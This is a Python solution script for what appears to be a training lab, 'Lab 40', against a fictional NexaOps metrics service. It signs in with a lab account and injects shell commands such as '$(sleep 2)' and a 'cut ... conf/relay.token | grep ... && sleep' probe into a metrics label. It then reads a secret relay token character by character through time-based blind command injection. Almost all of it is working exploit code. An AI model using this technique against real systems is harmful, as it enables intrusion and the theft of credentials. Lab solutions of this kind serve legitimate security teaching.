#!/usr/bin/env python3
"""Lab 40 solution: a retired metrics push that only answers in time (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account, reads where the relay keeps its token, confirms that
a label value sent to the retired v1 text endpoint runs in a shell (a 2-second sleep shows in the response time),
reads the 8-character relay token by bisection over the hexadecimal alphabet, and verifies it. Exits 0 when the
relay accepts the token.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ALPHABET = "0123456789abcdef"
SLEEP = 2


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def call(base, key, method, path, body=None, content_type="application/json"):
    data = None if body is None else (body.encode() if isinstance(body, str) else json.dumps(body).encode())
    request = urllib.request.Request(base + path, data=data, method=method,
                                     headers={"X-API-Key": key, "Content-Type": content_type})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def timed_push(base, key, label):
    """One v1 sample whose label value is `label`; returns the response time in seconds."""
    line = 'nxo_relay_selftest{site="%s"} 1\n' % label
    started = time.monotonic()
    status, body = call(base, key, "POST", "/api/v1/metrics", line, "text/plain")
    elapsed = time.monotonic() - started
    if status != 202:
        sys.exit(f"the v1 push answered {status}: {body}")
    return elapsed


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    started = time.monotonic()

    status, relay = call(base, key, "GET", "/api/v2/metrics/relay")
    source = relay.get("token", {}).get("source", "conf/relay.token")
    print(f"[1] relay {relay.get('relay')}: token in {source} ({relay.get('token', {}).get('format')})")

    baseline = max(timed_push(base, key, "fra1") for _ in range(3))
    threshold = baseline + SLEEP / 2
    slept = timed_push(base, key, f"$(sleep {SLEEP})")
    print(f"[2] baseline {baseline:.2f} s, a label of $(sleep {SLEEP}): {slept:.2f} s")
    if slept < threshold:
        sys.exit("no time signal: the label value is not run by a shell")

    def slow(position, chars):
        probe = f"$(cut -c{position} {source}|grep -q [{chars}]&&sleep {SLEEP})"
        return timed_push(base, key, probe) >= threshold

    token = ""
    for position in range(1, 9):
        for _attempt in range(2):
            candidates = ALPHABET
            while len(candidates) > 1:
                half = candidates[:len(candidates) // 2]
                candidates = half if slow(position, half) else candidates[len(half):]
            if slow(position, candidates):           # confirm before moving on
                break
        else:
            sys.exit(f"character {position} could not be confirmed")
        token += candidates
        print(f"[3] character {position}: {candidates}  ({token})")

    status, verdict = call(base, key, "POST", "/api/v2/metrics/relay-token/verify", {"token": token})
    print(f"[4] verify {token}: {status} {verdict}  ({time.monotonic() - started:.0f} s)")
    if not verdict.get("valid"):
        sys.exit("the relay did not accept the token")
    print(f"relay token: {token}")


if __name__ == "__main__":
    main()
